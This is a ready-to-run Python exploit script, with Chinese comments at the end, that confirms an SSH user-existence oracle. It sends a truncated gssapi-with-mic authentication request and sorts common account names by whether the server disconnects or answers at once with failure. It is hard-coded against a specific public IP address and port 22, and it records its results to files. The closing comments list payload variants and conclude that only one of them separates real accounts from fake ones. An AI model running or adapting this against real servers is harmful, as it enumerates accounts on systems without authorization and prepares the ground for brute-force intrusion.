#!/usr/bin/env python3
"""Confirm the gssapi-with-mic malformed-payload user-existence oracle.

Case: USERAUTH_REQUEST(user, ssh-connection, gssapi-with-mic) + uint32(1) and
no OID bytes (truncated).
Observed hypothesis: existing accounts -> sshd dispatches to userauth_gssapi,
payload parse fails -> protocol error / disconnect; non-existent accounts ->
sshd takes the invalid-user fake-auth path -> immediate USERAUTH_FAILURE(51).

Result: existing -> EOF_NO_RESPONSE (transport EOF ~0.14s after send)
        non-existent -> FAILURE51 in 0.002-0.003s
Needs paramiko (private API _handler_table/_send_message; tested on 5.1.0).
Change HOST/PORT/NAMES before use. One auth request per connection, 3s apart.
"""
import socket, threading, time, sys, json, logging
import paramiko
from paramiko.message import Message

HOST, PORT = '104.143.46.101', 22
SR, SA, UAR, UAF, UAS, UAB = 5, 6, 50, 51, 52, 53


def attempt(user, timeout=6.0):
    s = socket.create_connection((HOST, PORT), timeout=8)
    t = paramiko.Transport(s)
    ev = threading.Event(); box = {}

    def mk(pt):
        def h(m):
            rec = {'type': pt}
            try:
                if pt == UAF:
                    rec['methods'] = list(m.get_list()); rec['partial'] = m.get_boolean()
                elif pt == UAB:
                    rec['banner'] = m.get_string().decode('utf-8', 'replace')
                elif pt == 60:
                    rec['oid'] = m.get_string().decode('utf-8', 'replace')
            except Exception as e:
                rec['parse_err'] = repr(e)
            box['resp'] = rec; ev.set()
        return h

    for pt in (UAF, UAS, UAB, 60, 61, 62, 63, 64):
        t._handler_table[pt] = mk(pt)
    t._handler_table[SA] = lambda m: (box.__setitem__('service', m.get_text()), ev.set())
    t.start_client(timeout=8)
    m = Message(); m.add_byte(bytes([SR])); m.add_string('ssh-userauth')
    t._send_user_message(m)
    if not ev.wait(8):
        return {'user': user, 'result': 'no_service_accept'}
    ev.clear(); box.pop('resp', None)

    head = Message(); head.add_byte(bytes([UAR]))
    head.add_string(user); head.add_string('ssh-connection'); head.add_string('gssapi-with-mic')
    payload = head.asbytes() + (1).to_bytes(4, 'big')   # n=1, zero OID bytes -> truncated
    t0 = time.time()
    t._send_message(Message(payload))
    got = ev.wait(timeout)
    if got:
        resp = box.get('resp')
        result = 'FAILURE51' if resp.get('type') == 51 else 'OTHER_%s' % resp.get('type')
    else:
        result = 'EOF_NO_RESPONSE'
        resp = {'transport_active': t.is_active(), 'exc': repr(t.get_exception())}
    el = round(time.time() - t0, 3)
    try:
        t.close()
    except Exception:
        pass
    s.close()
    return {'user': user, 'result': result, 'elapsed': el, 'resp': resp}


NAMES = ['root', 'sshd', 'nobody', 'bin', 'daemon', 'adm', 'mail', 'ftp',
         'operator', 'games',
         'admin', 'www', 'nginx', 'test', 'ubuntu',
         'zzq9x7nonexist', 'qk4v8m2xzz', 'xk29f0plqq']

paramiko.util.log_to_file('paramiko_malformed2.log', level=logging.DEBUG)

out = []
for rnd in (1, 2):
    for u in NAMES:
        try:
            r = attempt(u)
        except Exception as e:
            r = {'user': u, 'result': 'ERR', 'error': repr(e)}
        r['round'] = rnd
        out.append(r)
        print(json.dumps(r, ensure_ascii=False)); sys.stdout.flush()
        time.sleep(3.0)

with open('gss_malformed_confirm.json', 'w') as f:
    json.dump(out, f, ensure_ascii=False, indent=1)

# ---------------------------------------------------------------------------
# 变体对照（同一脚本族 gss_malformed.py 的 CASES，用于排除误判）：
#   n1_no_oid      = u32(1)                      -> 唯一能区分用户的载荷
#   n1_oidlen100_5 = u32(1)+u32(100)+b'abcde'    -> 截断 OID，全部 51
#   n1_oidlen0     = u32(1)+u32(0)               -> 全部 51
#   n2_one_oid     = u32(2)+u32(9)+b'1.2.3.4.5'  -> 全部 51
#   trailing_junk  = u32(0)+b'\xff'*8            -> 全部 51
# 结论：只有「n=1 且零 OID 字节」才形成 存在/不存在 二分。
# ---------------------------------------------------------------------------